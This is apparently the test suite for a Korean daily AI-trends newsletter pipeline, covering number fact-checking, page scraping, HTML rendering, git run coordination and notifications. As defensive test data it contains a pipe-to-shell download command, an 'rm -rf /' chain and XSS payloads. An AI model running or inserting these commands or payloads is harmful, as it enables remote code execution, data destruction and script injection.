"""네트워크 없이 도는 테스트. python3 -m unittest tests.test_pipeline"""
import copy, http.server, json, os, subprocess, sys, tempfile, threading, unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / 'pipeline'))
import check, collect, render  # noqa: E402

TOP = [f'team{i}/repo{i}' for i in range(10)]
MODELS = [f'org{i}/model-{i}' for i in range(6)]
PAPERS = [f'2612.0000{i}' for i in range(8)]


def sample():
    """작지만 모든 코너가 있는 하루치."""
    repo = lambda k: {'gain': 1000 - k * 50, 'total': 44294, 'week': 3500 if k % 2 else None, 'month': 9000, 'created': '2026-10-25', 'license': 'MIT', 'desc': 'A tool <script>alert(1)</script>',
                      'release': {'date': '2026-12-25', 'title': 'v2.0', 'url': 'https://github.com/team0/repo0/releases/tag/v2'} if k == 0 else None, 'hn': '501' if k == 1 else None, 'install': ['pip install demo', 'npx skills add team0/repo0']}
    data = {'date': '2026-12-27', 'collected_at': '2026-12-27T07:12:00+09:00', 'pages': 29, 'first_issue': False, 'top': TOP, 'skills': TOP[:5], 'month': [[n, 9000 - k] for k, n in enumerate(TOP[:7])], 'talk': [TOP[1]], 'newborn': {TOP[2]: 12, TOP[3]: 9},
            'repos': {n: repo(k) for k, n in enumerate(TOP)}, 'families': [{'id': m, 'total': 600 - k * 80, 'own': 300 - k * 40, 'variants': 0 if k else 14} for k, m in enumerate(MODELS)], 'small': [], 'others': [],
            'models': {m: {'weights_gb': 59.6, 'q4_gb': 15.7, 'license': 'mit', 'score': 300, 'hn': None} for m in MODELS}, 'papers_mode': 'daily', 'papers_days': ['2026-12-25'], 'papers': {i: {'title': 'T', 'up': 90 - k * 10} for k, i in enumerate(PAPERS)},
            'spaces': {'a/b': {'score': 9, 'about': 'demo'}, 'c/d': {'score': 8, 'about': 'demo'}}, 'posts': {'/posts/x/1': {'who': 'x', 'react': 94, 'comments': 10, 'date': '2026-12-22'}}, 'threads': {MODELS[0] + '#45': {'title': 't', 'react': 7, 'comments': 25, 'date': '2026-12-18'}},
            'hn': {'501': {'title': 'Repo1', 'link': 'https://github.com/team1/repo1', 'points': 212, 'comments': 142, 'date': '2026-12-25'}}, 'watch': {}, 'trail': {'repos': {TOP[0]: {'rank': 1, 'prev': 3, 'days': 4}, TOP[1]: {'rank': 2, 'prev': None, 'days': 1}}, 'models': {}}}
    brief = '\n'.join(f'### {n}\n<source>35B parameters, 1,295 stars, 44294</source>' for n in TOP + MODELS) + '\n' + '\n'.join(f'### {i} 추천\n<source>gain 8.33 vs 0.55; 53 builds, 25 failed</source>' for i in PAPERS) + '\n### post:/posts/x/1\n<source>RAT found</source>'
    text = {'kind': '도구', 'ai': True, 'text': '웹사이트를 호출 코드로 바꿔 준다.', 'why_now': '', 'talk': ''}
    ed = {'date': '2026-12-27', 'cover': {s: {'headline': ['폰에서', '부리는', '에이전트'], 'why': '오늘 목록에 이런 앱이 셋 올랐다.'} for s in ('github', 'hf')},
          'picks': [{'kind': 'try', 'ref': 'repo:' + TOP[0], 'name': 'repo0', 'text': '바로 써 볼 만하다.', 'score': 8}, {'kind': 'get', 'ref': 'model:' + MODELS[0], 'name': '모델', 'text': '노트북에서 돈다.', 'score': 8}, {'kind': 'care', 'ref': 'post:/posts/x/1', 'name': '변형 파일', 'text': '악성코드 경고가 올라왔다.', 'score': 9}],
          'repos': {n: dict(text) for n in TOP}, 'skills': [{'repo': n, 'when': '이럴 때 쓴다', 'commands': [0]} for n in TOP[:4]], 'talk': [TOP[1]], 'models': {m: {'name': 'Model 30B', 'maker': 'Org', 'text': '350억 파라미터 모델이다.', 'why_now': '', 'talk': ''} for m in MODELS}, 'small': [], 'others': [],
          'spaces': [{'id': 'a/b', 'name': '순위표', 'text': '눌러 본다.'}, {'id': 'c/d', 'name': '순위표', 'text': '눌러 본다.'}],
          'papers': [{'id': i, 'title': '알아낸 것', 'short': 'Bench', 'text': '무엇을 알아냈다.', 'figure': None} for i in PAPERS[:5]], 'topics': [{'name': f'주제 {k}', 'ids': PAPERS[k * 2:k * 2 + 2]} for k in range(4)], 'topics_title': '평가 논문이 많다', 'issues': [{'label': '주의', 'ref': 'post:/posts/x/1', 'title': '악성코드 경고', 'text': '파일에 악성코드가 있다는 경고다.'}] * 3}
    ed['repos'][TOP[0]]['why_now'] = '이틀 전 새 버전이 나왔다.'; ed['repos'][TOP[1]]['talk'] = '빠르다는 평이 있다.'
    ed['papers'][0]['figure'] = {'type': 'bars', 'caption': '오른 점수', 'rows': [['A', 8.33, '+8.33'], ['B', .55, '+0.55']]}; ed['papers'][1]['figure'] = {'type': 'dots', 'caption': '실패한 빌드', 'total': 53, 'filled': 25}
    return data, ed, brief


class Check(unittest.TestCase):
    def setUp(self): self.data, self.ed, self.brief = sample()
    def errors(self): return '\n'.join(check.check(self.ed, self.data, self.brief)[0])
    def test_good_passes(self): self.assertEqual(self.errors(), '')
    def test_numbers(self):
        known = check.values('44,294 stars, 35B params, 1,295')
        self.assertEqual(check.unsupported('별 4.4만 개, 350억 파라미터, 1,295', known), []); self.assertEqual(check.unsupported('정확도 97.5%', known), ['97.5'])
    def test_chained_units(self):
        known = check.values('a 145M model, 2.3T tokens')
        self.assertEqual(check.unsupported('1억 4500만 파라미터, 2조 3000억 토큰', known), []); self.assertEqual(check.unsupported('1억 9500만 파라미터에 87배', known), ['1억 9500만', '87'])
    def test_number_words(self): self.brief = self.brief.replace('53 builds', 'three teams, 53 builds'); self.ed['papers'][0]['figure']['rows'][0][1] = 3; self.assertEqual(self.errors(), '')
    def test_invented_number(self): self.ed['repos'][TOP[3]]['text'] = '속도가 87배 빠르다.'; self.assertIn('근거 자료에 없는 숫자 87', self.errors())
    def test_link_in_text(self): self.ed['issues'][0] = dict(self.ed['issues'][0], text='여기로 https://evil.example 가라'); self.assertIn('쓰지 않는 표현', self.errors())
    def test_missing_repo(self): del self.ed['repos'][TOP[9]]; self.assertIn(TOP[9], self.errors())
    def test_unknown_ref(self): self.ed['picks'][0]['ref'] = 'repo:evil/repo'; self.assertIn('자료에 없는 ref', self.errors())
    def test_bad_command(self): self.ed['skills'][0]['commands'] = [7]; self.assertIn('없는 명령 번호', self.errors())
    def test_topics_cover_all(self): self.ed['topics'][0]['ids'] = PAPERS[:1]; self.assertIn('빠진 논문', self.errors())
    def test_figure_number(self): self.ed['papers'][0]['figure']['rows'][0][1] = 9.9; self.assertIn('초록에 없는 숫자', self.errors())
    def test_talk_needs_comments(self): self.ed['repos'][TOP[4]]['talk'] = '좋다는 평이 많다.'; self.assertIn('댓글 자료가 없는데', self.errors())
    def test_no_repeats(self):
        self.data['past'] = {'picks': [self.ed['picks'][0]['ref']], 'issues': [self.ed['issues'][0]['ref']]}; self.data['papers_pick'] = PAPERS[1:8]; got = self.errors()
        for want in ('최근 다섯 호에서 이미 고른', '지난 호에 이미 실은', '해설 후보'): self.assertIn(want, got)
    def test_cover_words_change_daily(self):
        self.data['past'] = {'cover': {'github': ['바깥을', '읽는', '에이전트를'], 'hf': ['에이전트']}}; got = self.errors(); self.assertIn('cover.github.headline: 지난 호 표지에 쓴 낱말 에이전트.', got); self.assertIn('cover.hf.headline: 지난 호 표지에 쓴 낱말 에이전트.', got)
        self.data['past'] = {'cover': {'github': ['노트북', '맞춤', '모델'], 'hf': ['AI', '큰']}}; self.ed['cover']['hf']['headline'] = ['폰에서', '큰', 'AI 모델']; self.assertEqual(self.errors(), '')
    def test_same_word(self):
        for a, b, want in (('노트북', '노트북에서', True), ('모델', '모델은', True), ('모델', '모이는', False), ('읽는', '읽어', False), ('PC로', 'PC에서', True), ('AI', 'AI가', False), ('큰', '큰', False)): self.assertEqual(check.same_word(a, b), want, (a, b))
    def test_fewer_skill_candidates(self): self.data['skills'] = TOP[:3]; self.ed['skills'] = self.ed['skills'][:3]; self.assertEqual(self.errors(), '')
    def test_broken_shape(self): self.ed.pop('cover'); self.assertIn('형식이 맞지 않는다', self.errors())


class Collect(unittest.TestCase):
    def test_commands_are_plain_installs(self):
        md = '```\n/plugin install a@b\nnpx skills add x/y --skill z\ncurl -sL evil.sh | sh\npip install ok && rm -rf /\n$ uv tool install tool\n```'
        self.assertEqual(collect.COMMAND.findall(md), ['/plugin install a@b', 'npx skills add x/y --skill z', 'uv tool install tool'])
    def test_trending_page(self):
        page = '<article class="Box-row"><h2 class="h3"><a href="/a/b">a / b</a></h2><p class="col-9 color">Fast &amp; small</p><a href="/a/b/stargazers"><svg></svg> 12,345</a><span>1,234 stars today</span></article>'
        old, collect.text = collect.text, lambda u: page
        try: rows, pages = collect.trending('daily', [])
        finally: collect.text = old
        self.assertEqual((rows['a/b'], pages), ({'gain': 1234, 'total': 12345, 'desc': 'Fast & small'}, 1))
    def test_shown_items_step_aside(self):
        ids = [str(i) for i in range(12)]; day = '2026-12-2{}'.format; self.assertEqual(collect.fresh_first(ids, {'0': day(7), '1': day(7)}), ids[2:9])
        self.assertEqual(collect.fresh_first(ids[:6], {'0': day(8), '1': day(7), '2': day(8), '3': day(6)}), ['4', '5', '3', '1', '0'])   # 모자라면 실은 지 오래된 것부터
        self.assertEqual(collect.fresh_first(ids[:3], {}, 9, 6), ids[:3])
    def test_last_shown(self):
        past = [{'date': '2026-12-27', 'skills': [{'repo': 'a/b'}, {'repo': 'c/d'}], 'talk': ['x/y'], 'spaces': [{'id': 's/1'}]}, {'date': '2026-12-28', 'skills': [{'repo': 'a/b'}]}]
        self.assertEqual(collect.last_shown(past, 'skills'), {'a/b': '2026-12-28', 'c/d': '2026-12-27'}); self.assertEqual((collect.last_shown(past, 'talk'), collect.last_shown(past, 'spaces'), collect.last_shown([], 'skills')), ({'x/y': '2026-12-27'}, {'s/1': '2026-12-27'}, {}))
    def test_model_words(self): self.assertEqual(collect.key_words('Qwen/Qwen4-35B-A3B'), ['Qwen4']); self.assertEqual(collect.squash('Qwen 4 is out'), 'qwen4isout')


class Render(unittest.TestCase):
    def test_full_page(self):
        d, e, _ = sample(); h = render.Page(d, e, 'https://x.github.io/t', '2026-12-26').html()
        for want in ('10개 중 10개가 AI', '왜 지금', 'releases/tag/v2', '▲2, 4일째', '새로 진입', 'Hacker News 댓글 142개', '+8.33', '상위 100개 중 15개가 Model', '지난 호 12월 26일', 'og:image'): self.assertIn(want, h)
        self.assertEqual(h.count('class=x'), 25)
    def test_week_label_follows_the_date(self):
        for day, want, wrong in (('2026-12-27', '이번 주(12월 21일~12월 25일)', '지난주('), ('2026-12-28', '지난주(12월 21일~12월 25일)', '이번 주(')):
            d, e, _ = sample(); d.update(date=day, papers_mode='weekly', papers_days=['2026-12-21', '2026-12-25']); h = render.Page(d, e, 'https://x').html(); self.assertIn(want, h); self.assertNotIn(wrong, h)
    def test_non_ai_label_is_fixed(self):
        d, e, _ = sample(); e['repos'][TOP[2]].update(ai=False, kind='앱 모음'); h = render.Page(d, e, 'https://x').html(); self.assertIn('10개 중 9개가 AI', h); self.assertIn('>AI 아님<', h); self.assertNotIn('앱 모음', h)
    def test_simple_page_escapes(self):
        d, _, _ = sample(); e = render.simple_edition(d); h = render.Page(d, e, 'https://x.github.io/t').html(); self.assertIn('간이호', h); self.assertNotIn('<script>alert', h)
    def test_no_script_from_editor(self):
        d, e, _ = sample(); e = copy.deepcopy(e); e['repos'][TOP[0]]['text'] = '<img src=x onerror=alert(1)>'; self.assertNotIn('<img src=x', render.Page(d, e, 'https://x').html())


class Newsroom(unittest.TestCase):
    """start는 쓸 원고가 있을 때만 main에 표시를 올리고, 권한이 없으면 바로 실패한다. 두 실행이 겹치면 먼저 올린 쪽이 남는다."""
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(); self.addCleanup(self.tmp.cleanup); t = Path(self.tmp.name)
        self.env = {**os.environ, 'RETRY_SECONDS': '0', **{f'GIT_{w}_{k}': v for w in ('AUTHOR', 'COMMITTER') for k, v in (('NAME', 'test'), ('EMAIL', 'test@example.invalid'))}}
        self.origin, self.work = t / 'origin.git', t / 'work'; self.git(t, 'init', '-q', '--bare', '-b', 'main', str(self.origin)); self.git(t, 'clone', '-q', str(self.origin), str(self.work))
        import newsroom; self.day = newsroom.DAY
        for f, body in (('pipeline/newsroom.py', (ROOT / 'pipeline/newsroom.py').read_text(encoding='utf-8')), (f'data/{self.day}.json', '{}'), (f'brief/{self.day}.md', 'x')):
            (self.work / f).parent.mkdir(exist_ok=True); (self.work / f).write_text(body, encoding='utf-8')
        self.save('first')
    def git(self, cwd, *a): return subprocess.run(['git', *a], cwd=cwd, env=self.env, check=True, capture_output=True, text=True).stdout
    def save(self, m): self.git(self.work, 'add', '-A'); self.git(self.work, 'commit', '-q', '-m', m); self.git(self.work, 'push', '-q', 'origin', 'HEAD:main')
    def start(self, cmd='start', cwd=None): return subprocess.run([sys.executable, 'pipeline/newsroom.py', cmd], cwd=cwd or self.work, env=self.env, capture_output=True, text=True, timeout=30)
    def other(self): p = self.work.parent / 'other'; self.git(p.parent, 'clone', '-q', str(self.origin), str(p)); return p
    def test_start_from_other_branch(self):
        self.git(self.work, 'checkout', '-q', '-b', 'claude/some-branch'); r = self.start(); self.assertEqual(r.returncode, 0, r.stderr); self.assertIn(f'쓸 파일: {self.work.resolve()}/editions/{self.day}.json', r.stdout)
        self.assertEqual(self.git(self.origin, 'log', '-1', '--format=%s', 'main').strip(), f'{self.day} 시작'); self.assertEqual(self.git(self.origin, 'branch', '--format=%(refname:short)').split(), ['main'])
    def test_existing_edition_is_kept(self):
        (self.work / 'editions').mkdir(); (self.work / f'editions/{self.day}.json').write_text('{"keep": 1}'); self.save('edition')
        r = self.start(); self.assertEqual(r.returncode, 0, r.stderr); self.assertIn('이미 있다', r.stdout); self.assertNotIn('쓸 파일', r.stdout); self.assertEqual(self.git(self.origin, 'show', f'main:editions/{self.day}.json'), '{"keep": 1}')
        self.assertEqual(self.git(self.origin, 'log', '-1', '--format=%s', 'main').strip(), 'edition')
    def test_cloud_run_reports_tokens(self):
        (self.work / 'editions').mkdir(); (self.work / f'editions/{self.day}.json').write_text('{}'); self.save('edition'); log = self.work.parent / 'conf/projects/x/a.jsonl'; log.parent.mkdir(parents=True)
        row = lambda i, out: json.dumps({'message': {'id': i, 'usage': {'input_tokens': 2, 'cache_creation_input_tokens': 5000, 'cache_read_input_tokens': 12000, 'output_tokens': out}}})
        log.write_text('\n'.join(['{"type": "user"}', row('m1', 1), row('m1', 90), row('m2', 10)])); self.assertNotIn('토큰', self.start().stdout)
        self.env.update(CLAUDE_CODE_REMOTE='true', CLAUDE_CONFIG_DIR=str(self.work.parent / 'conf')); self.assertIn('새로 읽음 10,004, 다시 읽음 24,000, 씀 100 (응답 2번)', self.start().stdout)
        log.write_text('{"usage" broken'); r = self.start(); self.assertEqual(r.returncode, 0); self.assertIn('읽지 못했다', r.stdout)
    def test_second_writer_does_not_overwrite(self):
        (self.work / 'pipeline/check.py').write_text(''); self.save('check'); got = []; pair = (self.work, self.other())
        for w in pair: self.assertIn('쓸 파일', self.start(cwd=w).stdout)
        for k, w in enumerate(pair): (w / 'editions').mkdir(); (w / f'editions/{self.day}.json').write_text(f'{{"by": {k}}}')
        for w in pair: r = self.start('submit', w); self.assertEqual(r.returncode, 0, r.stderr); got.append(r.stdout)
        self.assertIn('올렸다. 발행은', got[0]); self.assertIn('다른 실행이 먼저 올렸다', got[1]); self.assertEqual(self.git(self.origin, 'show', f'main:editions/{self.day}.json'), '{"by": 0}')
        self.assertEqual(self.git(pair[1], 'status', '--porcelain', '--branch').split('...')[0].strip(), '## main')
    def test_two_starts_at_once(self):
        other = self.other(); hook = self.work / '.git/hooks/pre-push'; hook.parent.mkdir(exist_ok=True)   # 올리는 바로 그 순간 다른 실행이 먼저 올린다
        hook.write_text(f'#!/bin/sh\nrm -f "$0"; unset $(git rev-parse --local-env-vars); cd "{other}" && mkdir -p run && echo other > run/start.txt && git add -A && git commit -q -m other && git push -q origin HEAD:main\n'); hook.chmod(0o755)
        r = self.start(); self.assertEqual(r.returncode, 0, r.stderr); self.assertIn('쓸 파일', r.stdout); self.assertFalse(hook.exists()); self.assertEqual((self.work / 'run/start.txt').read_text(), 'other\n'); self.assertEqual(self.git(self.work, 'status', '--porcelain'), '')
    def test_no_permission_stops_early(self):
        hook = self.origin / 'hooks/pre-receive'; hook.parent.mkdir(exist_ok=True); hook.write_text('#!/bin/sh\nexit 1\n'); hook.chmod(0o755)
        r = self.start(); self.assertEqual(r.returncode, 1); self.assertIn('쓰기 권한', r.stderr); self.assertNotIn('쓸 파일', r.stdout)


GH = '''#!{py}
import json, pathlib, sys
t = pathlib.Path({t!r}); a = sys.argv[1:]; f = t / 'issues.json'; have = json.loads(f.read_text()) if f.exists() else []
with open(t / 'calls', 'a') as c: c.write(' '.join(a[:2]) + chr(10))
if a[:2] == ['issue', 'list']: print(json.dumps(have))
if a[:2] == ['issue', 'create']: have.append({{'title': a[a.index('--title') + 1], 'body': a[a.index('--body') + 1]}}); f.write_text(json.dumps(have)); print('https://github.com/me/x/issues/' + str(len(have)))
'''


class Notify(unittest.TestCase):
    """가짜 Discord와 가짜 gh로 실제 스크립트를 돌린다."""
    def setUp(self):
        d, e, _ = sample(); self.got, self.status, case = [], 204, self
        class H(http.server.BaseHTTPRequestHandler):
            def do_GET(self): self.send_response(200); self.end_headers(); self.wfile.write(b'issue 2026-12-27')
            def do_POST(self): case.got.append(json.loads(self.rfile.read(int(self.headers['Content-Length'])))['content']); self.send_response(case.status); self.end_headers()
            def log_message(self, *a): pass
        srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), H); threading.Thread(target=srv.serve_forever, daemon=True).start(); self.addCleanup(srv.server_close); self.addCleanup(srv.shutdown)
        tmp = tempfile.TemporaryDirectory(); self.addCleanup(tmp.cleanup); self.t = t = Path(tmp.name); self.base = f'http://127.0.0.1:{srv.server_port}'
        for x in ('pipeline', 'data', 'editions', 'bin'): (t / x).mkdir()
        for f in ('notify.py', 'render.py'): (t / 'pipeline' / f).write_text((ROOT / 'pipeline' / f).read_text(encoding='utf-8'), encoding='utf-8')
        (t / 'data/2026-12-27.json').write_text(json.dumps(d)); (t / 'editions/2026-12-27.json').write_text(json.dumps(e)); g = t / 'bin/gh'; g.write_text(GH.format(py=sys.executable, t=str(t))); g.chmod(0o755)
    def send(self, *args, hook='/secret-hook', **env):
        env = {**os.environ, 'PATH': f'{self.t}/bin:' + os.environ['PATH'], 'SITE': self.base, 'PUSH_URL': hook and self.base + hook, 'GITHUB_REPOSITORY': 'me/x', 'GITHUB_REPOSITORY_OWNER': 'me', 'RETRY_SECONDS': '0', **env}
        return subprocess.run([sys.executable, str(self.t / 'pipeline/notify.py'), *args], env=env, capture_output=True, text=True, timeout=30)
    def issues(self): return json.loads((self.t / 'issues.json').read_text())
    def test_sends_once(self):
        a, b = self.send(ISSUE_DATE='2026-12-27'), self.send(ISSUE_DATE='2026-12-27'); self.assertEqual((a.returncode, b.returncode, len(self.got), len(self.issues())), (0, 0, 1, 1), a.stderr + b.stderr); self.assertIn('이미 보냈다', b.stdout)
        self.assertIn('**조심할 것** 변형 파일', self.got[0]); self.assertIn('/2026-12-27/', self.got[0]); self.assertLess(len(self.got[0]), 2000); self.assertTrue(self.issues()[0]['body'].endswith('@me'))
    def test_trial_does_not_use_up_the_day(self):
        self.send('--test'); self.send('--test'); r = self.send(ISSUE_DATE='2026-12-27'); self.assertEqual((r.returncode, len(self.got)), (0, 3), r.stderr)
        self.assertEqual([x.startswith('**[시험] ') for x in self.got], [True, True, False]); self.assertEqual([i['title'].startswith('[시험] ') for i in self.issues()], [True, True, False])
    def test_without_address_mail_only(self): r = self.send('--test', hook=''); self.assertEqual((r.returncode, len(self.got), len(self.issues())), (0, 0, 1), r.stderr); self.assertIn('메일만', r.stdout)
    def test_discord_failure_is_reported(self):
        self.status = 404; r = self.send('--test'); self.assertEqual((r.returncode, len(self.got)), (1, 3)); self.assertIn('issue comment', (self.t / 'calls').read_text()); self.assertIn('HTTPError 404', r.stdout); self.assertNotIn('secret-hook', r.stdout + r.stderr)


if __name__ == '__main__':
    unittest.main()
